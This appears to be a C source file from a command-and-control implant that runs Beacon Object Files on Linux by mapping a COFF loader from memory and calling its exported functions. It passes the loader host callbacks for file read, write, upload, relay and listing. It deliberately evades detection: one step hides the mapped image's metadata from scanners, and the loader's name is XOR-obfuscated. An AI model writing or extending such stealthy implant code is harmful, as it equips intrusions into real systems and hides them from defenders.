/*
 * bof.c — Linux BOF execution.
 *
 * The loader is the `coffloader_linux` dependency: an ELF shared object mapped
 * from memory through c2_module_map (src/platform/linux/elfload.c). The agent
 * never links it. Argument packing is core code (src/core/bof_args.c), so the
 * same packed buffer feeds this loader and the Windows COFFLoader DLL.
 */

#include "bof.h"

#include "obf.h"
#include "platform.h"

#include <stdlib.h>
#include <string.h>

typedef char *(*c2_bof_run_fn)(const uint8_t *obj_buf, size_t object_size,
                               const char *func_name, const uint8_t *args_buf,
                               int args_len);
typedef const char *(*c2_bof_err_fn)(void);
typedef void (*c2_bof_free_fn)(char *);
typedef size_t (*c2_bof_len_fn)(void);

c2_status c2_bof_run_len(const uint8_t *loader_so, size_t loader_len,
                         const uint8_t *bof, size_t bof_len,
                         const char *export_name, const uint8_t *args,
                         size_t args_len, const c2_bof_host *host, char **out,
                         size_t *out_len) {
  if (loader_so == NULL || loader_len == 0 || bof == NULL || bof_len == 0 ||
      out == NULL)
    return C2_ERR_ARG;
  *out = NULL;
  if (out_len != NULL)
    *out_len = 0;
  if (args_len > 0 && args == NULL)
    return C2_ERR_ARG;
  if (args_len > (size_t)0x7fffffff)
    return C2_ERR_OVERFLOW;

  char err[160];
  c2_module *mod = c2_module_map(loader_so, loader_len, err, sizeof(err));
  if (mod == NULL) {
    *out = c2_strdup(err[0] != '\0' ? err : "loader image rejected");
    return C2_ERR_IO;
  }

  if (host != NULL) {
    typedef void (*set_host_fn)(void *, c2_bof_read_fn, c2_bof_write_fn,
                                c2_bof_upload_fn, c2_bof_sha256_fn,
                                c2_bof_relay_fn, c2_bof_list_fn);
    set_host_fn set_host = (set_host_fn)c2_module_sym(mod, "SetHostBridge");
    if (set_host != NULL)
      set_host(host->ctx, host->read, host->write, host->upload, host->sha256,
               host->relay, host->list);
  }

  c2_bof_run_fn run = (c2_bof_run_fn)c2_module_sym(mod, "Run");
  c2_bof_err_fn last_err = (c2_bof_err_fn)c2_module_sym(mod, "LastError");
  c2_bof_free_fn release = (c2_bof_free_fn)c2_module_sym(mod, "Free");
  c2_bof_len_fn output_len = (c2_bof_len_fn)c2_module_sym(mod, "OutputLength");
  if (run == NULL || last_err == NULL || release == NULL) {
    c2_module_free(mod);
    return C2_ERR_UNSUPPORTED;
  }

  /* Every export is resolved; drop the on-disk image metadata a scanner keys
   * on. The loader's code and data stay mapped and runnable. */
  c2_module_hide(mod);

  char *o = run(bof, bof_len,
                (export_name != NULL && export_name[0]) ? export_name : "go",
                args, (int)args_len);
  if (o == NULL) {
    const char *e = last_err();
    if (e != NULL && e[0] != '\0')
      *out = c2_strdup(e);
    c2_module_free(mod);
    return C2_ERR_PROTO;
  }

  /* The loader owns the allocation; copy it out and free it before the image
   * is unmapped, then hand the copy to the caller. Output is a byte stream:
   * a loader with OutputLength preserves embedded NULs, older loaders fall
   * back to the string length. */
  size_t n = output_len != NULL ? output_len() : strlen(o);
  char *copy = (char *)malloc(n + 1);
  if (copy != NULL) {
    memcpy(copy, o, n);
    copy[n] = '\0';
  }
  release(o);
  c2_module_free(mod);
  if (copy == NULL)
    return C2_ERR_NOMEM;
  *out = copy;
  if (out_len != NULL)
    *out_len = n;
  return C2_OK;
}

c2_status c2_bof_run(const uint8_t *loader_so, size_t loader_len,
                     const uint8_t *bof, size_t bof_len,
                     const char *export_name, const uint8_t *args,
                     size_t args_len, const c2_bof_host *host, char **out) {
  return c2_bof_run_len(loader_so, loader_len, bof, bof_len, export_name, args,
                        args_len, host, out, NULL);
}

size_t c2_platform_bof_dependency(char *out, size_t cap) {
  /* "coffloader_linux", XORed with C2_OBF_KEY. */
  static const uint8_t name[] = {0x39, 0x35, 0x3c, 0x3c, 0x36, 0x35,
                                 0x3b, 0x3e, 0x3f, 0x28, 0x05, 0x36,
                                 0x33, 0x34, 0x2f, 0x22};
  return c2_obf_decode(name, sizeof(name), out, cap);
}
